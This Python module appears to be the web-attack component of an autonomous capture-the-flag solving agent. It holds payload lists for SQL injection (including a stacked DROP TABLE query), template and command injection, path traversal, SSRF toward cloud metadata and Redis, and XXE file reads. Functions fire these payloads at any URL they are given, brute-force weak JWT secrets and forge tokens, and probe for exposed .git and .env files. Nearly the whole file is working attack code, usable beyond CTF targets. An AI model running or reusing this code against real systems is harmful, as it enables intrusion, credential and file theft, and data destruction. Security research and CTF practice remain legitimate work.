"""
attacks/web.py — Web 方向攻击模块
SQLi / SSTI / 命令注入 / JWT / LFI / SSRF / XSS / 反序列化 / XXE
"""

from __future__ import annotations
from pathlib import Path
from typing import Any
import base64
import hashlib
import hmac
import itertools
import json
import logging
import re
import subprocess
import time
import urllib.parse

import requests

from .base import BaseAttacker, AttackPlan, AttackResult, extract_kv_str, FLAG_RE

logger = logging.getLogger("ctfagent.attacks.web")

# ── SQL 注入检测 payloads ──
SQLI_TEST_PAYLOADS = [
    # 基础探测
    ("'", "单引号"),
    ("\"", "双引号"),
    ("' OR '1'='1", "OR 恒真"),
    ("' OR 1=1 --", "OR 1=1 注释"),
    ("' OR '1'='1' --", "OR 恒真 注释"),
    ("\" OR \"1\"=\"1", "双引号 OR"),
    ("') OR ('1'='1", "括号闭合"),
    ("admin' --", "admin 注释"),
    ("admin' #", "admin #注释"),
    # 报错注入
    ("' AND 1=CONVERT(int, @@version) --", "报错 mssql"),
    ("' AND extractvalue(1, CONCAT(0x7e, @@version)) --", "报错 mysql"),
    ("' AND updatexml(1, CONCAT(0x7e, @@version), 1) --", "报错 mysql2"),
    # 时间盲注
    ("' OR IF(1=1, SLEEP(1), 0) --", "时间盲注 mysql"),
    ("' OR pg_sleep(1) --", "时间盲注 pg"),
    ("' WAITFOR DELAY '0:0:1' --", "时间盲注 mssql"),
    # UNION 探测
    ("' UNION SELECT NULL --", "UNION 探列数"),
    ("' UNION SELECT NULL,NULL --", "UNION 2列"),
    ("' UNION SELECT NULL,NULL,NULL --", "UNION 3列"),
    ("' UNION SELECT 1,2,3 --", "UNION 数字"),
    # 堆叠查询
    ("'; DROP TABLE IF EXISTS test --", "堆叠查询"),
    ("'; SELECT 1 --", "堆叠 SELECT"),
]

SSTI_TEST_PAYLOADS = [
    ("{{7*7}}", "Jinja2 基础"),
    ("{{7*'7'}}", "Jinja2 字符串乘"),
    ("${{7*7}}", "Jinja2 美元"),
    ("#{{7*7}}", "Ruby ERB"),
    ("<%= 7*7 %>", "ERB 风格"),
    ("${7*7}", "FreeMarker/Thymeleaf"),
    ("*{7*7}", "FreeMarker 星号"),
    ("{{config}}", "Jinja2 config 泄露"),
    ("{{''.__class__.__mro__}}", "Jinja2 MRO 探测"),
    ("{{self._TemplateReference__context}}", "Jinja2 context 泄露"),
]

CMD_INJECT_PAYLOADS = [
    (";id", "分号 id"),
    ("|id", "管道 id"),
    ("||id", "双管道 id"),
    ("& id &", "后台 id"),
    ("$(id)", "bash 替换"),
    ("`id`", "反引号"),
    ("';id;'", "引号闭合 id"),
    ('";id;"', "双引号闭合 id"),
    ("|cat /etc/passwd", "cat passwd"),
    ("|ls -la", "ls 探针"),
]

# ── JWT 弱密钥列表（最常用的）──
JWT_WEAK_KEYS = [
    "secret", "key", "password", "123456", "admin", "token",
    "jwt_secret", "my_secret", "supersecret", "pass", "changeme",
    "abc123", "test", "1234", "qwerty", "secret123", "flask-secret",
    "django-secret", "jwt", "node", "vue", "react", "express",
    "your-256-bit-secret", "your-256-bit-secret!",
]

# ── LFI 探测路径 ──
LFI_PAYLOADS = [
    "../../../../etc/passwd",
    "../../../../etc/passwd%00",
    "....//....//....//etc/passwd",
    "../../../../windows/win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=config.php",
    "php://filter/convert.base64-encode/resource=flag.php",
    "/proc/self/environ",
    "/proc/self/fd/0",
    "/var/log/apache2/access.log",
    "/var/log/nginx/access.log",
]

# ── SSRF 探测 ──
SSRF_PAYLOADS = [
    "http://127.0.0.1/",
    "http://localhost/",
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://169.254.169.254/",  # AWS metadata
    "file:///etc/passwd",
    "dict://127.0.0.1:6379/",  # Redis
    "gopher://127.0.0.1:6379/",
]

# ── XXE 探测 ──
XXE_PAYLOAD = """<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>"""


def _try_base64_decode(s: str) -> str | None:
    """尝试 base64 解码"""
    try:
        raw = base64.b64decode(s + "=" * (-len(s) % 4), validate=False)
        return raw.decode("utf-8", errors="replace")
    except Exception:
        return None


def _decode_jwt_payload(token: str) -> dict | None:
    """解码 JWT payload (不验签)"""
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return None
        payload = parts[1]
        # JWT base64url
        payload = payload.replace("-", "+").replace("_", "/")
        pad = 4 - len(payload) % 4
        if pad != 4:
            payload += "=" * pad
        decoded = base64.b64decode(payload)
        return json.loads(decoded)
    except Exception:
        return None


def _jwt_verify(token: str, key: str) -> bool:
    """验证 JWT 签名 (HS256)"""
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return False
        header_b64 = parts[0]
        payload_b64 = parts[1]
        sig_b64 = parts[2]

        message = f"{header_b64}.{payload_b64}".encode()
        expected_sig = hmac.new(key.encode(), message, hashlib.sha256).digest()
        # base64url decode actual sig
        actual_sig = base64.urlsafe_b64decode(sig_b64 + "==")

        return hmac.compare_digest(expected_sig, actual_sig)
    except Exception:
        return False


class WebAttacker(BaseAttacker):
    category = "Web"

    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.session = requests.Session()
        self.session.timeout = 15
        # 如果配置了代理则使用
        proxy = self.tools_cfg.get("proxy", "")
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

    def _base_url(self, challenge: dict, recon: dict) -> str:
        """从题目信息中提取目标 URL"""
        url = ""
        if recon and "http" in recon:
            url = recon["http"].get("url", "")
        if not url and challenge.get("instance"):
            url = challenge["instance"].get("url", "")
        if not url and challenge.get("description", ""):
            # 从描述中尝试提取 URL
            m = re.search(r'https?://[^\s\)\]"\'<>]+', challenge["description"])
            if m:
                url = m.group(0)
        return url.rstrip("/")

    def analyze(self, challenge, recon=None, rag_hits=None):
        plans = []
        url = self._base_url(challenge, recon or {})
        # 证据驱动：纳入 recon/附件/RAG，让侦察抓到的框架指纹、报错、cookie 等
        # 新证据也能触发对应攻击分支，而不是只看题面关键词。
        desc = self._evidence_text(challenge, recon, rag_hits)
        tags = " ".join(challenge.get("tags", [])).lower()

        # 1. 基础信息收集 —— 总是先做
        plans.append(AttackPlan(
            name="recon",
            description="基础信息收集：页面抓取、响应头、框架指纹",
            priority=1,
            args={"url": url},
        ))

        # 1b. 源码审计 —— 目标可达就做，优先级仅次于 recon。
        # 治本：大量 Web 题的源码直接印在首页（highlight_file/show_source/报错回显），
        # 而原计划只有 recon + 一串黑盒探测，会先盲跑 sqli/lfi/ssrf 等 5~6 步。
        # 变量1 实证：`eval("var_dump($$args);")` 与 `preg_match("/^\w+$/")` 就在页面上，
        # 却先跑了一轮盲测（recon/sqli_detect/cmd_inject/lfi/ssrf/common_paths）才轮到读源码。
        # 该计划会识别 sink/可控参数/过滤规则，并对"可直接验证"的 sink 有界试跑候选 payload。
        if url:
            plans.append(AttackPlan(
                name="source_audit",
                description="页面源码审计：识别危险 sink / 可控参数 / 过滤规则并验证候选 payload",
                priority=2,
                args={"url": url},
            ))

        # 2. SQL 注入 —— 关键词触发
        sql_kw = ["sql", "inject", "login", "search", "query", "id=", "page="]
        if any(k in desc or k in tags for k in sql_kw):
            plans.append(AttackPlan(
                name="sqli_detect",
                description="SQL 注入检测（报错/时间/UNION）",
                priority=2,
                args={"url": url, "mode": "full"},
            ))
        else:
            plans.append(AttackPlan(
                name="sqli_quick",
                description="SQL 注入快速探测（单引号/恒真）",
                priority=6,
                args={"url": url, "mode": "quick"},
            ))

        # 3. SSTI —— 关键词触发
        ssti_kw = ["ssti", "template", "jinja", "twig", "smarty", "velocity", "freemarker"]
        if any(k in desc or k in tags for k in ssti_kw):
            plans.append(AttackPlan(
                name="ssti",
                description="SSTI 模板注入检测",
                priority=2,
                args={"url": url},
            ))

        # 4. 命令注入
        cmd_kw = ["command", "exec", "rce", "ping", "ping", "cmd", "shell"]
        if any(k in desc or k in tags for k in cmd_kw):
            plans.append(AttackPlan(
                name="cmd_inject",
                description="命令注入检测",
                priority=2,
                args={"url": url},
            ))

        # 5. JWT
        jwt_kw = ["jwt", "token", "bearer", "json web token", "auth"]
        if any(k in desc or k in tags for k in jwt_kw):
            plans.append(AttackPlan(
                name="jwt_attack",
                description="JWT 解码分析 + 弱密钥爆破",
                priority=3,
                args={"url": url},
            ))

        # 6. LFI —— 关键词收紧：include/file/read 在源码里太常见（`include flag1.php` 就会误触发，
        # 变量1 实证：lfi 因源码里的 include 被拉进盲测批次），必须同时出现"用户可控的取文件名参数"
        # 才算证据。代码层的 include 由 source_audit 负责识别，不再靠这条关键词门。
        lfi_kw = ["lfi", "local file", "path traversal", "php://filter", "php://input",
                  "file=", "page=", "path=", "include=", "require=", "download=",
                  "read=", "load=", "template=", "doc=", "root="]
        if any(k in desc or k in tags for k in lfi_kw):
            plans.append(AttackPlan(
                name="lfi",
                description="本地文件包含探测",
                priority=3,
                args={"url": url},
            ))

        # 7. SSRF —— 同样收紧：裸 "url" 会命中绝大多数页面（变量1 实证：ssrf 被 "url" 误触发）。
        ssrf_kw = ["ssrf", "server-side request", "url=", "uri=", "target=", "dest=",
                   "destination=", "redirect=", "proxy=", "fetch=", "callback=", "webhook="]
        if any(k in desc or k in tags for k in ssrf_kw):
            plans.append(AttackPlan(
                name="ssrf",
                description="SSRF 服务端请求伪造探测",
                priority=4,
                args={"url": url},
            ))

        # 8. 反序列化
        deser_kw = ["deserial", "pickle", "php unserial", "java", "serializ"]
        if any(k in desc or k in tags for k in deser_kw):
            plans.append(AttackPlan(
                name="deser_analyze",
                description="反序列化漏洞分析",
                priority=3,
                args={"url": url},
            ))

        # 9. XXE
        xxe_kw = ["xxe", "xml", "soap", "xmlrpc", "svg upload"]
        if any(k in desc or k in tags for k in xxe_kw):
            plans.append(AttackPlan(
                name="xxe",
                description="XXE 外部实体注入探测",
                priority=4,
                args={"url": url},
            ))

        # 10. 通用 Web 扫描
        plans.append(AttackPlan(
            name="common_paths",
            description="通用路径扫描（robots、git、env、后台）",
            priority=7,
            args={"url": url},
        ))

        return sorted(plans, key=lambda p: p.priority)

    def execute(self, plan: AttackPlan) -> AttackResult:
        res = AttackResult(plan_name=plan.name)
        handler = getattr(self, f"_exec_{plan.name}", None)
        if handler:
            try:
                handler(res, plan.args)
            except Exception as e:
                res.error = str(e)
                logger.warning(f"Web {plan.name} failed: {e}")
        return res

    # ── 各攻击执行 ──

    def _exec_recon(self, res: AttackResult, args: dict):
        url = args.get("url", "")
        if not url:
            res.output = "无可用 URL"
            return
        try:
            r = self.session.get(url, timeout=20)
            res.output += f"状态码: {r.status_code}\n"
            res.output += f"Content-Type: {r.headers.get('Content-Type', '')}\n"
            res.output += f"Server: {r.headers.get('Server', '')}\n"
            res.output += f"X-Powered-By: {r.headers.get('X-Powered-By', '')}\n"
            # Set-Cookie 可能有线索
            if "Set-Cookie" in r.headers or "set-cookie" in r.headers:
                cookies = r.headers.get("Set-Cookie", "") or r.headers.get("set-cookie", "")
                res.output += f"Cookie: {cookies[:500]}\n"
            res.output += f"\n页面片段:\n{r.text[:3000]}"
            res.extract_flag(r.text)
            # 检测框架
            if "php" in r.text[:500].lower():
                res.output += "\n[!] 疑似 PHP"
            if "django" in r.text[:1000].lower():
                res.output += "\n[!] 疑似 Django"
            if "asp.net" in r.text[:1000].lower():
                res.output += "\n[!] 疑似 ASP.NET"
            if "laravel" in r.text[:2000].lower():
                res.output += "\n[!] 疑似 Laravel"
            if "wordpress" in r.text[:2000].lower():
                res.output += "\n[!] 疑似 WordPress"
            # 检测注入参数点
            forms = re.findall(r'<form[^>]*action=["\']([^"\']+)["\']', r.text, re.I)
            inputs = re.findall(r'<input[^>]+name=["\']([^"\']+)["\']', r.text, re.I)
            if forms:
                res.output += f"\n表单: {forms[:10]}"
            if inputs:
                res.output += f"\n输入参数: {inputs[:20]}"
        except requests.RequestException as e:
            res.error = str(e)

    def _exec_sqli_quick(self, res: AttackResult, args: dict):
        url = args.get("url", "")
        for payload, label in SQLI_TEST_PAYLOADS[:8]:  # 前 8 个快速测试
            try:
                # 尝试拼接到 url 参数
                test_url = url
                if "?" in url:
                    test_url = url + "&q=" + urllib.parse.quote(payload)
                    # 同时也替换第一个参数值
                    base, qs = url.split("?", 1)
                    params = dict(urllib.parse.parse_qsl(qs))
                    if params:
                        first_key = list(params.keys())[0]
                        params[first_key] = payload
                        test_url = base + "?" + urllib.parse.urlencode(params)
                r = self.session.get(test_url, timeout=10)
                r2 = self.session.get(url, timeout=10)
                diff = abs(len(r.text) - len(r2.text))
                res.output += f"[{label}] 状态={r.status_code} 长度差={diff}\n"
                if diff > 50:
                    res.output += f"  ⚡ 异常响应！可能注入点\n"
                if "sql" in r.text.lower() or "syntax" in r.text.lower() or "mysql" in r.text.lower():
                    res.output += f"  ⚡ 数据库报错！\n"
                    res.output += f"  错误信息: {r.text[:500]}\n"
                res.extract_flag(r.text)
            except requests.RequestException as e:
                res.output += f"[{label}] 错误: {e}\n"

    def _exec_sqli_detect(self, res: AttackResult, args: dict):
        """完整 SQL 注入检测"""
        url = args.get("url", "")
        res.output += f"[SQLi 完整检测] {url}\n"

        # 先快速探测参数点
        params_to_test = ["id", "page", "cat", "category", "user", "username",
                          "name", "search", "q", "s", "sort", "order", "type",
                          "view", "file", "download", "action"]

        try:
            # 先获取基础页
            r_base = self.session.get(url, timeout=10)
            base_len = len(r_base.text)
            res.output += f"基础页长度: {base_len}\n"

            # 从 URL 提取已有参数
            if "?" in url:
                base, qs = url.split("?", 1)
                existing_params = dict(urllib.parse.parse_qsl(qs))
            else:
                existing_params = {}

            # 测试参数
            test_params = existing_params or {params_to_test[0]: "1"}
            time_payloads = [
                ("' OR IF(1=1,SLEEP(2),0) --", 2.0),
                ("' OR pg_sleep(2) --", 2.0),
                ("' WAITFOR DELAY '0:0:2' --", 2.0),
            ]

            for param_name in list(test_params.keys())[:3]:
                # 报错测试
                for payload, label in SQLI_TEST_PAYLOADS:
                    test_params[param_name] = payload
                    try:
                        r = self.session.get(url.split("?")[0] if "?" in url else url,
                                             params=test_params, timeout=10)
                        diff = abs(len(r.text) - base_len)
                        if diff > 30 or "error" in r.text.lower() or "sql" in r.text.lower():
                            res.output += f"[{param_name}] {label}: 状态={r.status_code} 长度差={diff}\n"
                            if "error" in r.text.lower() or "syntax" in r.text.lower():
                                res.output += f"  响应片段: {r.text[:300]}\n"
                        res.extract_flag(r.text)
                    except requests.RequestException:
                        pass

                # 时间盲注
                for payload, delay in time_payloads:
                    test_params[param_name] = "' OR 1=1 --"
                    try:
                        t1 = time.time()
                        self.session.get(url.split("?")[0] if "?" in url else url,
                                         params=test_params, timeout=8)
                        t2 = time.time()

                        test_params[param_name] = "' OR 1=2 --"
                        t3 = time.time()
                        self.session.get(url.split("?")[0] if "?" in url else url,
                                         params=test_params, timeout=8)
                        t4 = time.time()

                        res.output += f"[{param_name}] 时间盲注: OR 1=1耗时={t2-t1:.1f}s | OR 1=2耗时={t4-t3:.1f}s\n"
                    except requests.RequestException:
                        pass
        except Exception as e:
            res.error = str(e)

    def _exec_ssti(self, res: AttackResult, args: dict):
        url = args.get("url", "")
        res.output += f"[SSTI 检测] {url}\n"
        params_to_test = ["name", "msg", "message", "user", "username",
                          "q", "query", "search", "input", "data"]

        existing_params = {}
        if "?" in url:
            _, qs = url.split("?", 1)
            existing_params = dict(urllib.parse.parse_qsl(qs))

        test_params = existing_params or {params_to_test[0]: "test"}

        for param_name in list(test_params.keys())[:3]:
            for payload, label in SSTI_TEST_PAYLOADS:
                test_params[param_name] = payload
                try:
                    r = self.session.get(
                        url.split("?")[0] if "?" in url else url,
                        params=test_params, timeout=10
                    )
                    if "49" in r.text:  # 7*7=49
                        res.output += f"[{param_name}] ⚡ 疑似 {label}: 响应含 49\n"
                    if "7777777" in r.text:  # 7*'7'=7777777
                        res.output += f"[{param_name}] ⚡ 疑似 {label}: 响应含 7777777\n"
                    res.extract_flag(r.text)
                except requests.RequestException:
                    pass

    def _exec_cmd_inject(self, res: AttackResult, args: dict):
        url = args.get("url", "")
        res.output += f"[命令注入检测] {url}\n"

        params_to_test = ["host", "ping", "ip", "domain", "url", "target",
                          "cmd", "command", "exec", "shell"]

        existing_params = {}
        if "?" in url:
            _, qs = url.split("?", 1)
            existing_params = dict(urllib.parse.parse_qsl(qs))

        test_params = existing_params or {params_to_test[0]: "127.0.0.1"}

        for param_name in list(test_params.keys())[:3]:
            for payload, label in CMD_INJECT_PAYLOADS:
                test_params[param_name] = payload
                try:
                    r = self.session.get(
                        url.split("?")[0] if "?" in url else url,
                        params=test_params, timeout=10
                    )
                    body = r.text.lower()
                    if "uid=" in body or "uid" in body and "gid" in body:
                        res.output += f"[{param_name}] ⚡ 疑似命令执行: {label}\n"
                        res.output += f"  响应: {r.text[:500]}\n"
                    if "root:" in body or "bin:" in body or "daemon:" in body:
                        res.output += f"[{param_name}] ⚡ 疑似文件读取: {label}\n"
                        res.output += f"  响应: {r.text[:500]}\n"
                    res.extract_flag(r.text)
                except requests.RequestException:
                    pass

    def _exec_jwt_attack(self, res: AttackResult, args: dict):
        url = args.get("url", "")
        res.output += f"[JWT 攻击] {url}\n"

        # 从响应头或页面找 JWT
        jwt_tokens = []

        try:
            r = self.session.get(url, timeout=10)
            # Cookie 中找
            for cookie in self.session.cookies:
                val = cookie.value
                parts = val.split(".")
                if len(parts) == 3:
                    try:
                        base64.urlsafe_b64decode(parts[0] + "==")
                        jwt_tokens.append(val)
                    except Exception:
                        pass
            # Authorization 头
            if "Authorization" in r.request.headers:
                auth = r.request.headers["Authorization"]
                if auth.startswith("Bearer "):
                    t = auth[7:]
                    if t.count(".") == 2:
                        jwt_tokens.append(t)
            # 页面文本中找
            for m in re.finditer(r'[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+', r.text):
                t = m.group(0)
                try:
                    parts = t.split(".")
                    base64.urlsafe_b64decode(parts[0] + "==")
                    base64.urlsafe_b64decode(parts[1] + "==")
                    jwt_tokens.append(t)
                except Exception:
                    pass
        except requests.RequestException as e:
            res.error = str(e)
            return

        if not jwt_tokens:
            res.output += "未发现 JWT token\n"
            return

        seen = set()
        for token in jwt_tokens:
            if token in seen:
                continue
            seen.add(token)
            payload = _decode_jwt_payload(token)
            res.output += f"\nJWT: {token[:50]}...\n"
            if payload:
                res.output += f"Payload: {json.dumps(payload, indent=2)}\n"
                # 检查 alg
                try:
                    header_b64 = token.split(".")[0]
                    hdr_json = base64.urlsafe_b64decode(header_b64 + "==")
                    header = json.loads(hdr_json)
                    alg = header.get("alg", "")
                    res.output += f"算法: {alg}\n"
                    if alg == "none":
                        res.output += "⚠️ alg=none！可伪造\n"
                    if "kid" in header:
                        res.output += f"kid: {header['kid']} (可能存在注入)\n"
                except Exception:
                    pass

                # 弱密钥爆破
                for key in JWT_WEAK_KEYS:
                    if _jwt_verify(token, key):
                        res.output += f"\n⚡⚡ JWT 弱密钥: {key} ⚡⚡\n"
                        # 尝试伪造
                        forged = self._forge_jwt(payload, key, header)
                        res.output += f"伪造 JWT: {forged[:60]}...\n"
                        break
                else:
                    res.output += "弱密钥爆破未命中\n"

    def _forge_jwt(self, payload: dict, key: str, header: dict | None = None) -> str:
        """伪造 JWT"""
        if header is None:
            header = {"alg": "HS256", "typ": "JWT"}
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(header).encode()
        ).rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(payload).encode()
        ).rstrip(b"=").decode()
        message = f"{header_b64}.{payload_b64}".encode()
        sig = hmac.new(key.encode(), message, hashlib.sha256).digest()
        sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b"=").decode()
        return f"{header_b64}.{payload_b64}.{sig_b64}"

    # 危险 sink 规则：(正则, 类别, 说明, 该类别的通用候选 payload)
    _SINK_RULES = (
        (r'\$\$\s*[A-Za-z_$]', 'variable_variables',
         '变量变量 $$x —— 把参数值当变量名解引用（题目提示"flag 在变量里"时优先）', ('GLOBALS',)),
        (r'\b(eval|assert)\s*\(', 'code_eval', '直接代码执行 eval/assert', ()),
        (r'\bcreate_function\s*\(', 'create_function', 'create_function 代码执行', ()),
        (r'preg_replace\s*\(\s*[\'"][^\'"]*/[a-z]*e', 'preg_e', 'preg_replace /e 修饰符代码执行', ()),
        (r'\b(include|require)(_once)?\b', 'include', '文件包含 include/require', ()),
        (r'\bunserialize\s*\(', 'unserialize', '反序列化', ()),
        (r'\bextract\s*\(|\bparse_str\s*\(', 'var_overwrite', '变量覆盖 extract/parse_str', ('GLOBALS',)),
        (r'\b(system|exec|shell_exec|passthru|popen|proc_open)\s*\(', 'cmd_exec', '命令执行', ()),
        (r'\b(file_get_contents|curl_exec|fsockopen)\s*\(', 'ssrf_or_read', 'SSRF / 服务端文件读取', ()),
        (r'\bmd5\s*\([^)]*\)\s*==|\b==\s*(md5|sha1)\s*\(', 'magic_hash',
         '弱类型比较（0e 魔术哈希）', ('240610708',)),
    )
    # 源码里提到的落点文件名 → 提示 flag 可能所在
    _SRC_HINTS = ('flag.php', 'flag1.php', 'flag.txt', 'flag', 'www.zip', 'backup',
                  '.git', '.bak', '.swp', 'index.php.bak')
    _PARAM_RE = re.compile(r"\$_(?:GET|POST|REQUEST|COOKIE)\s*\[\s*['\"]([A-Za-z_][A-Za-z0-9_]{0,30})['\"]\s*\]")
    _FILTER_RE = re.compile(r"(preg_match|strlen|intval|ctype_\w+|preg_replace)\s*\([^)]{0,140}\)")

    def _exec_source_audit(self, res: AttackResult, args: dict):
        """页面源码审计：识别危险 sink / 可控参数 / 过滤规则，并对可验证的 sink 有界试跑候选。

        治本目标：把"先读源码再打"变成默认动作。大量 Web 题的源码直接印在首页
        （highlight_file / show_source / 报错回显），原计划却只有 recon + 一串黑盒探测，
        会先盲跑 5~6 步。本计划同时做两件事：
          1) 把 sink / 参数 / 过滤三元组摊开给自主循环，让它据此构造 payload；
          2) 对"能直接验证"的 sink 有界自动试跑（含变量变量 dump 出变量名后的二段利用），
             命中即置 success，不再把可解的东西只当提示留给后面。
        """
        url = args.get("url", "")
        res.output += f"[源码审计] {url}\n"
        if not url:
            res.output += "无可用 URL\n"
            return
        try:
            r = self.session.get(url, timeout=20)
        except Exception as e:
            res.error = str(e)
            res.output += f"取页面失败: {e}\n"
            return
        body = r.text or ""
        res.extract_flag(body)
        res.output += f"状态码 {r.status_code}  长度 {len(body)}\n"

        # ---- 1. sink 识别 ----
        found: list[tuple[str, str, tuple[str, ...]]] = []
        for pat, kind, desc, cands in self._SINK_RULES:
            if re.search(pat, body, re.I):
                found.append((kind, desc, tuple(cands)))
        if found:
            res.output += "危险 sink:\n" + ''.join(f"  - [{k}] {d}\n" for k, d, _ in found)
        else:
            res.output += "危险 sink: 未识别到显式 sink（可能是纯黑盒题，转常规探测）\n"

        # ---- 2. 可控参数与过滤规则（payload 的构造约束）----
        params = list(dict.fromkeys(self._PARAM_RE.findall(body)))
        if params:
            res.output += f"可控参数: {params}\n"
        filters = self._FILTER_RE.findall(body)
        if filters:
            res.output += "过滤/校验: " + '; '.join(str(f)[:80] for f in filters[:4]) + "\n"
            for kw, note in (('preg_match', '正则白名单'), ('intval', '强制整型'),
                             ('strlen', '长度限制'), ('ctype_', '字符类型限制'),
                             ('preg_replace', '替换过滤')):
                if any(kw in str(f) for f in filters):
                    res.output += f"  [!] {note}：先确认绕过条件再构造 payload\n"

        # ---- 3. flag 落点线索 ----
        low = body.lower()
        hints = [h for h in self._SRC_HINTS if h in low]
        if hints:
            res.output += f"源码提到的文件/落点: {hints[:8]}\n"

        if not params:
            res.output += "无可控参数：跳过自动验证（改为按 sink 提示手工构造）\n"
            return

        # ---- 4. 对可验证 sink 有界试跑 ----
        kinds = {k for k, _, _ in found}
        cands: list[str] = []
        if kinds & {'variable_variables', 'var_overwrite'}:
            # 变量变量/变量覆盖：GLOBALS 常是"一次 dump 出全部变量"的万能钥匙
            cands += ['GLOBALS', '_GET', '_REQUEST']
        if 'cmd_exec' in kinds:
            cands += [';id', '|id', '`id`', '$(id)']
        if 'include' in kinds:
            cands += ['php://filter/convert.base64-encode/resource=flag.php',
                      'php://filter/convert/base64-encode/resource=flag1.php',
                      'php://filter/convert.base64-encode/resource=index.php']
        for _, _, extra in found:
            cands += list(extra)
        if not cands:
            res.output += "已识别 sink 但没有可直接验证的候选，交由自主循环构造。\n"
            return

        param = params[0]
        res.output += f"自动验证（有界，参数取 {param}）:\n"
        tried: list[str] = []
        skip = {'_GET', '_POST', '_REQUEST', '_SERVER', '_COOKIE', 'GLOBALS', 'argv', 'argc',
                'HTTP_SERVER_VARS', '_FILES', '_ENV', '_SESSION'}
        for payload in list(dict.fromkeys(cands))[:6]:
            try:
                rr = self.session.get(url, params={param: payload}, timeout=12)
            except Exception:
                continue
            tried.append(f"{param}={payload}")
            res.output += f"  {param}={payload} -> {rr.status_code} 长度 {len(rr.text)}\n"
            if res.extract_flag(rr.text):
                res.success = True
                res.output += f"[+] 命中 flag（{param}={payload}）\n"
                return
            # 变量变量二段利用：先从 dump 里取出变量名，再点上名字读值
            names = re.findall(r'\["([A-Za-z_][A-Za-z0-9_]{0,30})"\]\s*=>', rr.text)
            for name in names[:8]:
                if name in skip:
                    continue
                try:
                    r2 = self.session.get(url, params={param: name}, timeout=12)
                except Exception:
                    continue
                if res.extract_flag(r2.text):
                    res.success = True
                    res.output += (f"[+] 命中 flag（{param}={name}；"
                                   f"由 {param}={payload} dump 出的变量名二次利用）\n")
                    return
        res.output += "已试候选: " + ', '.join(tried) + "\n"
        res.output += ("结论：以上为源码证据驱动的利用路径；若候选未命中，"
                       "按「可控参数 + 过滤规则 + sink」三元组构造并验证。\n")

    def _exec_lfi(self, res: AttackResult, args: dict):
        url = args.get("url", "")
        res.output += f"[LFI 探测] {url}\n"
        existing_params = {}
        if "?" in url:
            _, qs = url.split("?", 1)
            existing_params = dict(urllib.parse.parse_qsl(qs))

        if not existing_params:
            # 尝试常见参数
            lfi_params = ["file", "page", "include", "path", "template",
                         "load", "read", "document", "root", "dir"]
            test_params = {lfi_params[0]: "../../../../etc/passwd"}
        else:
            test_params = existing_params.copy()

        for param_name in list(test_params.keys()):
            for payload in LFI_PAYLOADS:
                test_params[param_name] = payload
                try:
                    r = self.session.get(
                        url.split("?")[0] if "?" in url else url,
                        params=test_params, timeout=10
                    )
                    if "root:" in r.text or "daemon:" in r.text or "bin/false" in r.text:
                        res.output += f"[{param_name}] ⚡ LFI 成功! payload={payload}\n"
                        res.output += f"  响应: {r.text[:1000]}\n"
                        res.extract_flag(r.text)
                    elif "[extensions]" in r.text:  # win.ini
                        res.output += f"[{param_name}] ⚡ LFI (Windows)! payload={payload}\n"
                        res.output += f"  响应: {r.text[:1000]}\n"
                    elif "PD9waHA" in r.text or "base64" in r.text.lower():
                        res.output += f"[{param_name}] ⚡ PHP filter! payload={payload}\n"
                        if "PD9waHA" in r.text:
                            decoded = _try_base64_decode(r.text.strip())
                            if decoded:
                                res.output += f"  解码: {decoded[:500]}\n"
                                res.extract_flag(decoded)
                except requests.RequestException:
                    pass

    def _exec_common_paths(self, res: AttackResult, args: dict):
        url = args.get("url", "")
        res.output += f"[通用路径扫描] {url}\n"
        paths = [
            "/robots.txt", "/sitemap.xml", "/.git/HEAD", "/.git/config",
            "/.env", "/admin", "/flag", "/flag.txt", "/flag.php",
            "/backup", "/.htaccess", "/config.php", "/config.json",
            "/wp-admin", "/api/", "/swagger", "/api-docs", "/graphql",
            "/console", "/debug", "/phpinfo.php", "/info.php",
            "/.DS_Store", "/crossdomain.xml", "/sitemap.xml",
        ]
        for path in paths:
            try:
                full = url.rstrip("/") + path
                r = self.session.get(full, timeout=8)
                if r.status_code in (200, 201, 403, 401):
                    snippet = r.text[:300] if r.status_code != 403 else "(403 Forbidden)"
                    res.output += f"  [{r.status_code}] {path}\n"
                    if r.status_code == 200:
                        res.extract_flag(r.text)
                        if "refs/heads" in r.text:
                            res.output += f"    ⚡ .git 泄露!\n"
                        if "APP_KEY=" in r.text or "DB_PASSWORD" in r.text:
                            res.output += f"    ⚡ .env 泄露!\n"
            except requests.RequestException:
                pass
